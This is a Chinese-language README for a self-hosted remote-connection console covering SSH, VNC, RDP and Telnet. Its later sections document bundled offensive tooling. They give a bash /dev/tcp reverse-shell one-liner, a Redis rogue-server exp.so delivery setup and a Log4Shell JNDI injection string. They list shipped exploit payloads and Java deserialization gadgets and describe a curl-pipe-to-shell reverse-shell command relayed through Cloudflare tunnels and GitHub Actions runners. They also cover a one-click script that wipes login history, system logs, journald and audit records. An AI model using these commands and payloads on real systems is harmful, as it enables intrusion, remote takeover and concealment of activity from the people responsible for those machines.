# 远程连接管理器（Remote Connect Manager）

[English](README.md) | **简体中文**

[![Docker Pulls](https://img.shields.io/docker/pulls/hktalent/remote-connect-manager)](https://hub.docker.com/r/hktalent/remote-connect-manager)
[![Image Size](https://img.shields.io/docker/image-size/hktalent/remote-connect-manager/latest)](https://hub.docker.com/r/hktalent/remote-connect-manager/tags)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)

一个自托管的 Web 控制台，把分散的 SSH / VNC / RDP / Telnet 目标集中登记成卡片，点击卡片即可直接在浏览器里操作远程会话；每个卡片用该连接最后一次的界面截图作为背景，一眼就能看出每台机器当前的状态。

![演示](img/demo.jpg)

## 桌面版（macOS / Windows / Linux）

发布页（GitHub Releases）里除了命令行版，还提供**桌面版**：同一个程序加 `--desktop` 参数，
只监听 `127.0.0.1` 的随机端口，启动后自动用应用窗口（Chrome/Edge `--app`）打开界面，双击即用。

| 平台 | 文件 |
| --- | --- |
| macOS Apple Silicon | `remote-connect-manager-desktop_<版本>_darwin_arm64.app.zip` |
| macOS Intel | `remote-connect-manager-desktop_<版本>_darwin_amd64.app.zip` |
| Windows x86_64 | `remote-connect-manager-desktop_<版本>_windows_amd64.zip` |
| Linux x86_64 / arm64 | `remote-connect-manager-desktop_<版本>_linux_{amd64,arm64}.tar.gz` |

- macOS 是**未签名**的 `.app`（没有 Apple 开发者证书）：首次右键「打开」，或 `xattr -dr com.apple.quarantine RemoteConnectManager.app`。
- 数据目录：桌面版默认用用户配置目录（macOS `~/Library/Application Support/remote-connect-manager`、Windows `%APPDATA%\remote-connect-manager`、Linux `~/.config/remote-connect-manager`），可用 `RCM_DATA_DIR` 覆盖；日志写到 `<数据目录>/desktop.log`（Windows 版是无控制台 exe，日志只能看这个文件）。
- 源码运行：`go build -o rcm . && ./rcm --desktop`；`RCM_NO_OPEN=1` 只起服务不开窗口（CI / 无图形环境）。
- **命令行模式与 Docker 完全保留**：不带 `--desktop` 就是原来的服务程序（默认 `:8080`，`PORT` 可改），Dockerfile / docker-compose 用法不变。

## 快速开始（Docker）

镜像已发布在 Docker Hub（`linux/amd64`，`latest` / `20261118` 两个 tag，同一 digest `sha256:6a7c9611…`），一条命令拉起（RDP / Telnet 另需 `guacd`，见「Docker 构建」）：

```bash
docker run -d --name remote-connect-manager \
  -p 8088:8080 \
  -p 8888:8888 -p 6379:6379 -p 1389:1389 -p 8090:8090 -p 1099:1099 \
  -e NETCAT_PUBLIC_HOST=192.168.0.135 \
  -v "$PWD/data:/app/data" \
  hktalent/remote-connect-manager:latest
```

打开 <http://localhost:8088>，**第一次访问会让你创建管理员帐号**（没有默认账号密码），创建后即可使用；配置、密钥、截图与 Web Netcat 载荷都落在挂载的 `./data`。

## 项目介绍

日常要维护多台 Kali / Linux / Windows 主机时，配置散落在各个客户端里，每次都要重新翻 IP、端口、密钥。这个项目把「配置登记 + 一键连接 + 界面留影」做成一个页面：

- 后端 Go（Gin + gorilla/websocket），用 `golang.org/x/crypto/ssh` 直连 SSH，用 noVNC 协议代理 VNC，用 Guacamole 协议经 `guacd` 连接 RDP 与 Telnet。
- 前端纯静态（xterm.js / noVNC / guacamole-common-js），全部依赖本地化到 `web/vendor/`，通过 `embed.FS` 打进二进制，离线可用。
- 配置与密钥以 JSON 形式落盘到 `data/workspaces/<帐号ID>/`（多帐号隔离），截图存同目录 `screenshots/`，直接挂载卷即可迁移备份。
- 一份代码三种用法：**桌面版**（`--desktop`，自动开应用窗口）、**命令行/服务模式**（默认 `:8080`）、**Docker**（`docker-compose.yml`）。

## 功能介绍

### 连接管理

- SSH / VNC / RDP / Telnet 四种类型统一登记：名称、主机、端口、用户名、分辨率、认证方式。
- 卡片网格展示；有截图时用最后界面图作背景，没有截图时显示类型图标。
- **历史截图幻灯**：卡片先显示这条连接最后一次的画面，然后在这几张历史图之间轮播，14 种 CSS 过渡随机挑（淡入、四向滑动、缩放进出、XY 翻转、擦除、圆形展开、模糊、旋转、故障抖动）。两层叠着交替，切换过程中不会出现空卡片；每张卡片的起播时间各自错开，整墙卡片不会齐刷刷一起闪，标签页在后台时暂停。
- **截图保留张数**：默认每条连接留 `30` 张，落盘在 `workspaces/<工作区>/screenshots/<连接ID>_<纳秒>.png`。在顶栏 ⚙ 设置里改（`0` = 一张都不留：上传直接丢弃、已有文件删除、卡片退回类型图标）。改小会立刻裁掉多余文件；上传接口会回带生效的 `keep`，前端据此即时反应。
- **3D 卡片墙（长按 Ctrl 约 0.65 秒）**：卡片被搬到一圈会自转的圆柱上（每张卡 `rotateY(...) translateZ(...)`，整环 `preserve-3d`），**搬的是同一批 DOM 节点**，所以点击进连接、⚙ 编辑、✕ 删除全都照旧。默认慢速自转 4.5°/秒（设置里可改，填 0 就只靠鼠标），鼠标悬停某张卡时暂停，可拖动旋转、滚轮缩放半径、`←/→` 微调、`Esc` 或 ✕ 退出；点卡片直接开会话并退出墙。背面朝向的卡片用 `backface-visibility` 隐藏；重新渲染卡片前会自动退出墙，不会弄丢节点。
- 卡片右上角提供「编辑配置」「删除」；点击卡片打开会话窗口。
- 会话中的连接卡片会高亮并标注「运行中」，用来区分正在使用的连接。

### SSH 会话

- 支持密钥登录与密码登录；密钥登录时可选择密钥库中的任意私钥。
- 自动扫描 `~/.ssh`：`id_rsa`、`id_rsa.pub`、`authorized_keys` 等文件在启动时自动导入密钥库，同名同内容跳过，同名不同内容自动加哈希后缀，避免覆盖。
- 交互式终端（xterm.js + PTY），窗口大小变化会把 `cols/rows` 同步给远端，`vim`、`htop`、`tmux` 都能正常使用。
- **终端自适应**：用 `ResizeObserver` 监听会话容器，浏览器窗口缩放、全屏切换、布局变化时自动重排并同步 PTY 行列数，不会出现内容溢出或留白。
- **系统剪贴板粘贴**：在会话里直接按 `Cmd+V`（macOS）/ `Ctrl+V`（Windows、Linux）即可粘贴，无需右键菜单；终端用 bracketed paste，`vim` 等全屏程序也不会错位。
- **终端复制**：用鼠标选中文本后按 `Cmd+C`（macOS）/ `Ctrl+Shift+C`（Windows、Linux）即可写入系统剪贴板；`Ctrl+C` 仍保留为发送 SIGINT。canvas 渲染的选区不是 DOM 选区，浏览器原生复制无法直接取到，所以由前端接管。VNC / RDP / Telnet 没有可选中的文本层，需要在远端桌面里复制，文本经剪贴板通道自动写回本地。
- **服务器聊天（会话工具栏 `💬`）**：在新窗口打开聊天，频道取**服务器网卡的 MAC 地址**（只读采集，优先默认路由那块网卡，跳过 docker/veth/tun 等虚拟网卡），同一台机器的人不用先约定房间名就会进同一个房间；读不到 MAC，或本来就是 VNC / RDP / Telnet 时，频道退回 `ip:port`。每条连接复用同一个窗口，当前频道会提示出来，也写在按钮的悬停说明里。
- **顶栏 `💬`（常驻）**：位于退出图标前，新窗口打开公共**团队房间** —— `https://chat.51pwn.com/?cnId=remote-connect-manager&atRd=true&stChat=1`（频道固定为 `remote-connect-manager`，开启已读回执）。窗口名与会话级聊天分开，两个可以同时开。

### 连接状态与重连

- 会话头部有状态灯：**连接中…**（黄，脉动）→ **已连接**（绿）→ **已断开**（红）。绿灯以**收到远端第一个字节**为准（WebSocket 打开不算连上），SSH 认证失败会直接红灯并打印 `[连接失败] 原因`；12 秒收不到任何输出会提示 `[连接超时]`，不会出现"绿灯但一片空白"。
- **快捷键**：`Ctrl+X` 关闭当前会话；`Ctrl+R` 对当前 SSH 会话执行重连（**已连接时不会抢**，Ctrl+R 仍然是 shell 的 `reverse-i-search`；浏览器刷新也一并被拦掉，不会误刷新页面）。
- 断开后终端内会打印 `[连接已断开，点 ↻ 重连]`，同时工具栏出现 **↻** 重连按钮，点一下即用原配置重建 SSH 会话与 WebSocket，终端缓冲保留、命令历史照旧。
- **目录跟踪与还原**，三个来源依次校准（只有前两个是权威来源）：
  1. **提示符**里的路径——zsh/Kali 的两行提示符 `┌──(root)-[/home/kali]` + 下一行 `└─#`（换行、颜色控制符都能跨过）、`[~/work]$`（`~` 会按登录用户名展开成真实路径），bash 的 `user@host:/home/kali#`，以及精简 shell（alpine ash / busybox）的 `host:/etc#`（ANSI 颜色先剥离）；
  2. **`pwd` 的输出**——你敲 `pwd` 回车后，下一行绝对路径直接作为当前目录（比解析 `cd` 更可信）；
  3. **输入里的 `cd` 跟踪**——纯本地路径运算，只用于 SFTP 面板定位，不写「最后目录」。
  权威来源会把目录写进「最后已知目录」并落盘 `data/cwd.json`（断开、容器重启都还在），另存一份供 SFTP 面板定位用。
- **下次登录 / ↻ 重连自动回到上次目录**：shell 一吐出提示符（或输出静默 120ms、最迟 1.5s）后端就以**普通输入**的方式执行一条 `cd '<目录>'`（实测从 WebSocket 建立到命令发出约 70ms），只发这一条、只发一次，不做存在性探测、不清屏、不拼接其它命令。因此终端里只会看到这一条 `cd`（这是你要求的"推送执行"）；目录不存在时 shell 自己报错并停在 `$HOME`。
- 登录过程**不执行任何远端探测命令**：家目录起点按用户名本地推断（`root` → `/root`，其它 → `/home/<user>`），不再 `printf "$HOME"`、也不再 `cd && pwd` 校验。
- **空闲不断线**：后端每 15s 发一次 SSH `keepalive@openssh.com`（单次失败只记日志、**连续 3 次**（约 45s）才判定链路死亡），WebSocket 每 15s 同时发 Ping 控制帧和**空数据帧**（空帧是为了让 nginx 之类反向代理的 idle timeout 不会按"无数据"掐断，默认 60s 就会掐）。实测空闲 **7 分钟**连接不掉。
- 断开原因会写进服务端日志，便于定位：`docker logs remote-connect-manager | grep "[ssh"` 可看到 `会话结束 用时=… 原因=keepalive 连续失败 / 远端输出结束 / websocket 读失败 …`。

### SFTP 文件管理与端口转发

- **SFTP 文件管理**：SSH 会话工具栏点「🗂」打开面板，可浏览目录、进上级、直接输入路径跳转、下载文件、上传文件、新建目录、删除文件/目录。后端复用同一套密钥/密码认证，按需建立独立 SFTP 连接，用完即断。
- **打开即对齐 shell 的 pwd**：面板启动时先取该会话的当前目录——优先从**提示符**里的路径读取（如 zsh 的 `┌──(root)-[/home/kali]└─#`、`[~/work]$`，ANSI 颜色已剥离），其次用对输入里 `cd` 的跟踪结果；面板打开时**不再**为校验目录去远端执行 `cd && pwd`（少一次远端命令、也避免把半截路径回退成父目录）。
- **打开即定位到当前目录（对齐 `pwd`）**：面板打开时会向后端取该 SSH 会话的 shell 当前目录——后端从终端输入里解析 `cd`（支持 `cd`、`cd ~/x`、`cd -`、相对路径、引号、`&&`/`;` 串联，忽略方向键等 ESC 序列），再由远端执行 `cd <目录> && pwd` 校验成真实路径，**显示的就是 `pwd` 的输出**（符号链接保留你看到的写法）。目录已被删除时自动回退到最近存在的父目录；还没有会话记录（如 `tmux` 里切过目录）时回落到 `$HOME`。
- **命令历史面板**：SSH 会话头部点「🕘」打开，自动记录你在终端里执行过的命令（记录以回车时终端里实际显示的那一行为准，所以 Tab 补全、方向键回放的命令也是完整命令；行尾反斜杠续行、引号未闭合的多行命令会合并成一条完整命令，面板里以「多行」标记 + `⏎` 展示，单击填入的是带换行的原文）（**相同的命令只保留一份**，再次执行时移到最前，方便点击复用；默认保留最近 200 条，面板顶部可改成 10–2000），按连接分开存在浏览器 localStorage。单击某条把命令**填入**终端（不执行），`Shift+单击` 直接执行；支持单条 ✕ 删除、勾选后「删除选中(n)」批量删除、一键清空。批量删除同样是**异步摘行、不整表重绘**，无闪烁。
- **批量选择与删除**：每行行首复选框 + 表头全选（支持半选态），选中后工具栏出现「删除选中 (n)」，一次删除多个文件/目录；目录按递归删除（非空目录也能一次删掉）。
- **异步删除、界面不闪烁**：删除采用异步提交，成功后只把对应行从列表里摘掉，**不整表重绘**，因此没有闪烁、滚动位置和当前路径都不变，空目录时才切到「空目录」提示；批量里个别项失败不影响其余项，失败行标红、悬停文件名可看失败原因。
- **SSH 端口转发**：SSH 会话工具栏点「⇄」，弹窗内先选方向：
  - **正向（本地转发，等价 `ssh -L`）**：在**你本机/容器**开一个端口，流量经 SSH 送到**跳板机侧**的目标。例：目标 `127.0.0.1:3306`（MySQL）→ 宿主机访问 `localhost:20000` 即连到远端 MySQL。
    `ssh -L 20000:127.0.0.1:3306 user@跳板机`
  - **反向（远端转发，等价 `ssh -R`）**：在**跳板机**上开一个端口，流量经 SSH 回到**你本机/容器**的服务。例：远端监听 `8080`、本机目标 `127.0.0.1:3000` → 在跳板机上访问 `localhost:8080` 即到你本机 3000 端口。
    `ssh -R 8080:127.0.0.1:3000 user@跳板机`
  - 反向的远端端口由你指定；需要远端 sshd `AllowTcpForwarding yes`，若要让跳板机之外的机器访问还需 `GatewayPorts yes` 且监听地址填 `0.0.0.0`。
- 路由：`POST /api/tunnels`（`{connection_id, mode:"local"|"remote", remote_host, remote_port}` 或 `{..., listen_host, listen_port, local_host, local_port}`）、`GET /api/tunnels`、`DELETE /api/tunnels/:id`。
- 正向的本地端口取自 `TUNNEL_PORT_BASE`~`TUNNEL_PORT_MAX`（默认 20000-20010），Docker 已把该区间映射到宿主机，因此在宿主机用 `localhost:20000` 即可访问远端内网服务（MySQL、Redis、内部 Web 等）。
- 隧道随进程生命周期存在，重启应用后需重新创建；连接断开时会自动释放端口。
- **粘贴 / 拖拽上传（仅 SSH）**：把文件或文件夹从 Finder / 资源管理器拖进 SSH 会话窗口，或复制后在会话里按 `Cmd+V` / `Ctrl+V`，文件会直接落到远端当前目录，右下角浮层显示逐个上传的进度、成功数与失败原因。
  - 目标目录：文件面板（「🗂」）打开时用它的当前目录，否则用该账号的 home（`pwd` 语义，即 SFTP 的初始目录）。
  - 文件夹会递归上传并自动创建子目录；同名文件直接覆盖。
  - 粘贴优先判断剪贴板里是否有文件，有文件就上传、不当作文本粘贴；拖拽遮罩只在真正携带文件时出现。
  - 浏览器兼容性：拖拽在 Chrome / Edge / Safari 上支持文件与文件夹；Firefox 能拖文件但不支持文件夹（`webkitGetAsEntry` 缺失）；Chrome 对「Finder 里直接复制文件再粘贴」支持不稳定，推荐用拖拽。
  - VNC / RDP / Telnet 没有文件通道，在会话里粘贴文件会提示改用 SSH 或共享盘。
- **拖出下载**：文件面板里的文件名可直接拖到桌面或 Finder / 资源管理器中的文件夹，松手即落成文件。依赖浏览器的 `DownloadURL`，Chrome / Edge 支持，Safari / Firefox 不支持。
- **同步到本地目录**：点「同步到本地」，选一个本地文件夹，当前远端目录会递归写入其下的同名子目录（保留目录层级与空目录），右下角浮层显示进度与失败项，关闭浮层即取消。基于 File System Access API，仅 Chrome / Edge 可用（需 HTTPS 或 localhost），目录只写一次、不建立持续同步关系。

### 文件与剪贴板能力对比

| 能力 | SSH | RDP | VNC | Telnet |
| --- | --- | --- | --- | --- |
| 上传 | 拖拽 / 粘贴 / 「🗂」面板上传 | 「⇪」写入共享盘 | 无 | 无 |
| 下载 | 面板下载、拖出到桌面、同步到本地 | 共享盘面板下载、拖出、同步到本地 | 无 | 无 |
| 复制文本到本地 | 选中后 `Cmd+C` / `Ctrl+Shift+C` | 远端桌面内复制后自动写回 | 远端桌面内复制后自动写回 | 同 RDP |
| 本地文本粘贴到远端 | `Cmd+V` / `Ctrl+V` | 同左 | 同左 | 同左 |

> 浏览器不允许网页把任意文件 / 文件夹写入系统剪贴板，所以「在远端复制文件，再到本地 Finder / 资源管理器粘贴」在 Web 端无法实现；等价做法是文件面板的「拖出下载」和「同步到本地」。

### 密钥管理

- 密钥列表：名称、来源（哪个 `~/.ssh` 文件）、创建时间、公钥内容。
- 生成新密钥、导入密钥、重新扫描 `~/.ssh`、一键复制公钥。
- 密钥可编辑：改名称、改私钥正文、改公钥；改名会同步更新所有引用该密钥的连接配置，改正文会校验是否是合法私钥。
- 识别加密私钥（带 passphrase）：列表标记「（加密）」，连接时在密码栏填入口令即可。

### Web Netcat（端口监听 / 反弹 Shell / 特征应答）

浏览器里直接管理一组 TCP 监听端口：把接入的连接当成反弹 shell 终端操作，或按「请求特征 → payload」规则自动应答 Exp。

- **入口**：三种方式都能建监听 —— ①顶栏「+ 新建连接」把类型选成「Netcat 监听（Web Netcat）」，直接在弹窗里配监听端口、模式、自动命令集和规则；②顶栏「网络监听」弹窗里点「+ 新建监听」（高级参数更全）；③监听保存后会像其它连接一样出现在卡片区，卡片右侧可直接启停 / 编辑 / 删除，点卡片进监听详情和会话终端。
- **监听管理**：任意端口、任意模式，支持新建 / 编辑 / 启停 / 删除；配置持久化在 `data/netcat.json`，勾选「保存后立即启动」的监听在服务重启时会自动恢复。同一端口不允许被两个监听占用，绑定失败会在界面上显示原因。
- **浏览器终端**：每个接入连接都是一条会话，点「终端」即在网页里用 xterm 操作；进入时先回放该会话此前的输出（最长 512 KB），之后实时双向透传。终端下方还提供命令输入框，按回车即下发（无 WebSocket 时走 REST `exec`）。断开会话会立即关闭 TCP 连接。
- **自动命令集**（`shell` 模式）：连接建立后按配置自动下发命令，每行一条：
  - `id` —— 立即发送；
  - `uname -a | 300` —— 等 300 ms 再发；
  - `cat /etc/passwd @ \$` —— 等输出命中正则 `\$` 后再发（默认最多等 10 s）。
  - 命令会自动补换行；每条下发都会写进事件流水，便于复盘。
- **规则引擎（核心）**：一个监听可同时挂多条规则，任意一条命中即推送对应 payload：
  - 匹配方式：`contains`（子串，默认）、`prefix`（连接开头）、`suffix`、`regex`（正则）、`hex`（十六进制字节，如 `00 01 02`）；
  - 匹配窗口默认 4 KB，**跨 TCP 分片也能命中**（如先发 `exp.` 再发 `so`）；命中后清空窗口，同一段数据不会重复触发，新数据仍可再次命中；
  - 载荷来源：`text`、`base64`、`file`（引用 `data/netcat-payloads/` 下的文件，如 `exp.so`、`Exploit.class`、`gadget.jar`）；
  - 发送包装：原样发送，或 `bulk`（Redis 协议 `$<len>\r\n...\r\n`，用于下发模块 / RDB）；
  - 每连接命中次数上限、命中后延迟发送、发送完成是否主动断开，都可单独配置；
  - 所有命中与推送都记录在「事件」页签（时间、来源 IP、命中的规则、发送字节数）。
- **服务类型内置应答**（规则之外再叠加协议层应答，两者可同时生效）：

| 模式 | 内置行为 |
| --- | --- |
| `shell` | 反弹 shell 终端：浏览器交互 + 自动命令集 |
| `raw` | 只发 banner、按规则应答，适合蜜罐 / 通用端口 |
| `redis` | Rogue Server：`PING → +PONG`、`REPLCONF/AUTH/SELECT/... → +OK`、`INFO` 返回伪造信息、`PSYNC → +FULLRESYNC` 并下发默认 payload；配合规则（特征 `exp.so` / `PSYNC`，包装 `bulk`）即可完成 `exp.so` 模块投递 |
| `ldap` | 最小可用 LDAPv3：`BindRequest → success`，`SearchRequest → SearchResultEntry`（`javaClassName` / `javaFactory` / `javaCodeBase` / `javaReferenceAddress` / `javaSerializedData`）+ `SearchResultDone`；也可配置 Referral（`resultCode 10`）让客户端改连其它 LDAP/RMI |
| `rmi` | 回 `JRMI` 协议头，收到客户端数据后发送配置的原始载荷（base64 或文件），适合投递序列化 gadget |
| `http` | JNDI CodeBase 服务：按请求路径返回 `data/netcat-payloads/` 里的文件（`.class` 自动 `application/java-vm`、`.jar` 为 `application/java-archive`），未命中时返回配置的固定响应 |

- **Payload 文件管理**：界面右上「Payload 文件」可上传 / 删除二进制载荷，规则与服务应答按文件名引用，不用重启。
- **典型用法**：

```bash
# 1) 反弹 shell：监听 8888（shell 模式），目标机执行
bash -c 'bash -i >& /dev/tcp/<服务端IP>/8888 0>&1'

# 2) Redis Rogue：监听 6379（redis 模式），规则「exp.so 请求」→ 文件 exp.so，包装 bulk
#    受害机 redis-cli 执行 SLAVEOF <服务端IP> 6379 后，模块即被写入其工作目录

# 3) Log4Shell / JNDI：
#    - ldap 监听 1389：javaCodeBase=http://<服务端IP>:8081/
#    - http 监听 8081：serve_payload_dir=true，上传 Exploit.class
#    - 触发点注入 ${jndi:ldap://<服务端IP>:1389/Exploit}
```

#### 监听配置字段（`data/netcat.json`）

界面能配的东西都能直接改 JSON（改完刷新页面生效；运行中的监听会按新配置重启）：

```json
{
  "listeners": [
    {
      "name": "Redis Rogue（6379）",
      "bind": "0.0.0.0",
      "port": 6379,
      "mode": "redis",
      "auto_start": true,
      "rules": [
        { "name": "exp.so 请求", "enabled": true, "match_type": "contains",
          "pattern": "exp.so", "payload_type": "file", "payload_file": "exp.so",
          "wrap": "bulk", "delay_ms": 50, "close_after": true },
        { "name": "PSYNC 复制同步", "enabled": true, "match_type": "contains",
          "pattern": "PSYNC", "payload_type": "file", "payload_file": "exp.so", "wrap": "bulk" },
        { "name": "HELLO 探测", "enabled": true, "match_type": "hex",
          "pattern": "48 45 4c 4c 4f", "payload_type": "text", "payload": "+PONG\r\n" }
      ]
    }
  ]
}
```

监听（`listeners[]`）字段：

| 字段 | 说明 |
| --- | --- |
| `id` / `name` | 唯一 ID（自动生成）/ 显示名 |
| `bind` / `port` | 绑定地址（默认 `0.0.0.0`）/ 端口，1-65535，同一端口只能有一个监听 |
| `mode` | `shell` / `raw` / `redis` / `ldap` / `rmi` / `http` |
| `auto_start` | 服务启动时自动监听（含容器重启） |
| `banner` | 连接建立后立即发送的内容，支持 `\n` 转义 |
| `auto_cmds` | 仅 `shell`：`cmd`、`delay_ms`、`wait_for`（正则，等输出命中再发）、`max_wait_ms`（默认 10 s） |
| `rules` | 规则数组，见下表；一个监听可挂任意多条，命中互不影响 |
| `max_conns` / `initial_delay_ms` | 并发连接上限 / 首次发送前延迟 |
| `java_code_base` / `java_class_name` / `java_factory` | `ldap`：返回给客户端的 CodeBase 与类名，CodeBase 形如 `http://<IP>:<端口>/` |
| `jndi_ref_address` / `java_serialized_payload` / `ldap_referral` | `ldap`：`javaReferenceAddress` / `javaSerializedData`（base64）/ 非空则返回 Referral（resultCode 10） |
| `payload` / `payload_file` | `rmi`：收到客户端数据后发送的 base64 载荷或 payload 文件名（文件优先） |
| `http_status` / `http_content_type` / `http_body` / `serve_payload_dir` | `http`：固定响应，以及是否按请求路径从 payload 目录取文件 |

规则（`rules[]`）字段：

| 字段 | 说明 |
| --- | --- |
| `enabled` | 关掉即不参与匹配，配置保留 |
| `match_type` | `contains`（默认）/ `prefix` / `suffix` / `regex` / `hex` |
| `pattern` | 特征；`hex` 用空格分隔十六进制字节，如 `00 01 02` |
| `ignore_case` | 大小写不敏感（对 `contains` / `prefix` / `suffix` / `regex` 生效） |
| `window` | 参与匹配的滚动窗口字节数，默认 4096；跨 TCP 分片也能命中 |
| `payload_type` / `payload` / `payload_file` | `text` / `base64` / `file`（文件在 `data/netcat-payloads/`） |
| `wrap` | 空=原样发送；`bulk`=Redis 批量字符串 `$<len>\r\n<payload>\r\n` |
| `send_times` | 每条连接最多命中几次，`0`=不限 |
| `delay_ms` | 命中后延迟多少毫秒再发 |
| `close_after` | 发送完成后主动断开该连接 |

> 一个监听同时挂「`exp.so` 请求」和「`PSYNC`」两条规则，就是 Redis Rogue 投递模块的标准配法；再加一条 `hex` 规则即可兼容二进制协议探测。

#### 内置 Exp Payload（`payloads/`）

仓库自带一组可直接用的 exp 载荷，启动时自动复制到 `data/netcat-payloads/`（同名文件已存在则保留，不覆盖你上传的），规则 / LDAP / RMI 直接按文件名引用即可：

| 文件 | 用途 |
| --- | --- |
| `exp.so` | Redis Rogue 模块（x86-64 ELF，`MODULE LOAD ./exp.so` 后可用 `shell.exec "命令"`），随附 `exp.c.example` / `exp.so-README.md` |
| `Exploit.class` | JNDI 远程类（Log4Shell 等 LDAP/RMI 注入，CodeBase 直接下载执行） |
| `JNDIObject.class` / `FileDownloader.class` | LDAP Reference 的 ObjectFactory / 远程下载类 |
| `spark-rce.jar` / `yaml-rce.jar` | CodeBase 指向 jar 的场景（`javaCodeBase=.../jar` + `javaClassName`） |
| `cc1` / `cc6` / `cc9` / `cb1` | Java 反序列化 gadget（CommonsCollections / CommonsBeanutils），用于 RMI 模式直接发送 |
| `JRMPClient2_LdapUrl` | JRMPClient 载荷（让目标回连指定 LDAP） |

种子监听（首次启动生成；redis / ldap / http / rmi 默认自启，反弹 shell 需手动启动）：

| 端口 | 模式 | 已配置内容 |
| --- | --- | --- |
| 8888 | shell | 自动下发 `id` / `uname -a` / `pwd`，浏览器终端接管 |
| 6379 | redis | Rogue 应答 + 两条规则（`exp.so` 请求、`PSYNC`）→ 文件 `exp.so`、`bulk` 包装 |
| 1389 | ldap | JNDI Reference：`javaClassName/javaFactory=Exploit`，`javaCodeBase=http://$NETCAT_PUBLIC_HOST:8090/` |
| 8090 | http | JNDI CodeBase 文件服务（`/Exploit.class`、`/exp.so` 按路径返回） |
| 1099 | rmi | 回 `JRMI` 头后发送 `cc6` 序列化载荷（换成别的文件即换 gadget） |

- `NETCAT_PUBLIC_HOST`：生成 LDAP 的 `javaCodeBase` 用的对外主机，默认 `127.0.0.1`；容器/局域网打靶时在 `.env` 或环境里设成目标机能访问到的本机 IP，例如 `NETCAT_PUBLIC_HOST=192.168.0.123`。
- Docker 部署已映射 `8888 / 6379 / 1389 / 8090 / 1099` 与 `9000-9010`，换端口时同步改 `docker-compose.yml`。

### 云隧道回连 Shell（cloudflared + GitHub Actions）

把公网域名（默认 `rsh.51pwn.com`）经 cloudflared 映射到本机监听端口，用本地 GitHub 账号自动创建一个公开仓库，推送 tag 触发 Actions runner 以 pty 运行 `bash -li` 回连；「云回连」面板会为每个回连自动弹出独立网页终端，`vi` / `top` / `more` 的快捷键、颜色与行列宽度和 SSH 登录一致。

![云回连面板：一键启动后的网页终端](img/rsh-demo.png)

#### P2P Web Reverse Shell 特性总览

不需要公网 IP，也不需要在路由器/防火墙上开任何入站端口：浏览器 ⇄ 本服务 ⇄ Cloudflare 隧道 ⇄ 对端，两端都是主动外连，链路上没有监听在公网的 shell。对端把 shell 反连回来，你在浏览器里用完整终端操作，所以叫 **P2P Web Reverse Shell**。

**为什么用它（优点与特色）**

- **保护自己 / 隐私保护**：不必直接暴露你自己的 IP 和主机。用 GitHub 公开临时仓库的 Actions runner 作为中间操作平台，对端只看到 Cloudflare 隧道，浏览器只跟你的服务通信；临时仓库在所有网页终端关闭后自动删除，不留痕迹。
- **一次连接可连续操作约 3 小时**：会话由 runner 上的工作流承载，适合长时间调试、运维与操作；实际时长受 GitHub 单次 job 时限与工作流 `timeout-minutes` 影响，可按需调整。
- **真正的 P2P 反连**：两端都主动外连。任何私有内网机器只要能出站访问 Cloudflare，就能回连到你映射出去的域名，形成 p2p-reverse-shell；多层 NAT、无公网 IP、不开入站端口也能用。
- **任意机器一条命令**：`curl -fsSL https://r18.51pwn.com | sh`，无需预装 agent，cloudflared 缺失时自动下载。
- **完整终端体验**：`vi`、`top`、`more`、`htop` 的快捷键、颜色与文本宽度与 SSH 登录一致。
- **多路并发、互不干扰**：最多 120 条回连，各自独立浮动终端。
- **会话即焚 + 一键清理痕迹**：连接关闭 10 秒后清除会话与缓存输出；「清理」按钮把脚本中心的清理脚本推送到指定窗口执行。
- **不保存敏感信息**：gh 令牌与 cloudflared 凭据只存在你指定的环境里。

```text
浏览器 (xterm.js)
   ⇅  WebSocket  /ws/rsh/:id
本服务（监听 0.0.0.0:4433）
   ⇅  Cloudflare Tunnel：rsh.51pwn.com → tcp://host.docker.internal:4433
对端：cloudflared access tcp  +  pty 里的 bash -li / sh -li
```

**三种发起方式，任选其一**

| 方式 | 动作 | 适合场景 |
| --- | --- | --- |
| 面板一键启动 | 「云回连 → 一键启动并回连」：开始监听 → 拉起 cloudflared（可关）→ 建公开临时仓库 → 写工作流与 pty 脚本 → 推 tag → runner 回连 | 借 GitHub Actions 免费 runner 当对端 |
| 任意机器一条命令 | `curl -fsSL https://r18.51pwn.com \| sh` | 手上有可直接执行命令的 Linux / macOS 主机 |
| 手动推 tag | 在自己仓库里复用同一套工作流，push `rsh-*` tag | 固定用自己的仓库或私有 runner |

**对端脚本做了什么**（[`scripts/rsh-agent.sh`](scripts/rsh-agent.sh)，由本服务在 `r18.51pwn.com` 直接下发，任何路径都返回脚本）

1. `cloudflared access tcp --hostname <隧道域名> --url 127.0.0.1:<临时端口>`：把远端隧道映射到本机回环端口，不需要 root，也不监听公网；
2. 用 `pty.fork()` 起 `sh -li`（缺少完整 python3 时自动退回 `socat EXEC:...,pty`），把 pty 与该 TCP 双向桥接；
3. 自动设置 `TERM=xterm-256color`、`COLORTERM=truecolor`、`LANG=C.UTF-8`、`PAGER=less`、`LESS=-R`，并按浏览器尺寸下发 `stty rows/cols` —— `vi`、`top`、`more`、`htop` 的快捷键、颜色、文本宽度因此与 SSH 登录一致；
4. 退出或 Ctrl-C 时清理 cloudflared；本机缺少 cloudflared 时自动下载 Linux 版。

**多路并发**：每条回连是一条独立 TCP 会话（上限 120 条），在网页里各对应一个独立浮动终端，互不干扰。窗口与连接的对应关系由会话 ID 绑定：点哪个窗口的「清理」就只推送到那个窗口，窗口重连后仍指向同一条回连。

**会话即焚**：连接关闭 10 秒后，服务端把该会话从列表移除并清空其缓存的历史输出；网页列表也立即不再显示已结束的连接，不保留回连痕迹。

**一键清理痕迹**：SSH 终端右上角、Netcat / 回连窗口标题栏的「清理」按钮，会把「脚本中心」里的 `清理登录痕迹`（`clean-traces`）脚本以 base64 分块写入远端临时文件后执行，执行完即删除。脚本内容统一在「脚本中心」编辑，改一次对所有终端生效；覆盖 shell / 工具历史、`wtmp`/`btmp`/`lastlog`、常见发行版系统日志、journald 与 audit，非 root 时只清当前用户痕迹。

**必要条件（缺一不可，先对照这张表准备）**

| 条件 | 用途 | 默认值 / 做法 |
| --- | --- | --- |
| Cloudflare 账号 + 一条命名隧道 | 把公网流量送回本服务；需要 tunnel token 或 credentials JSON（本程序不保存这些内容） | `cloudflared tunnel create <名字>` |
| TCP 回连域名 | 专供 shell 回连的子域名 | `rsh.51pwn.com`，ingress 指向 `tcp://host.docker.internal:4433` |
| 脚本下发域名（HTTP） | 给远端机器下发一键回连脚本，任何路径都返回脚本 | `r18.51pwn.com`，ingress 指向 `http://host.docker.internal:8088` |
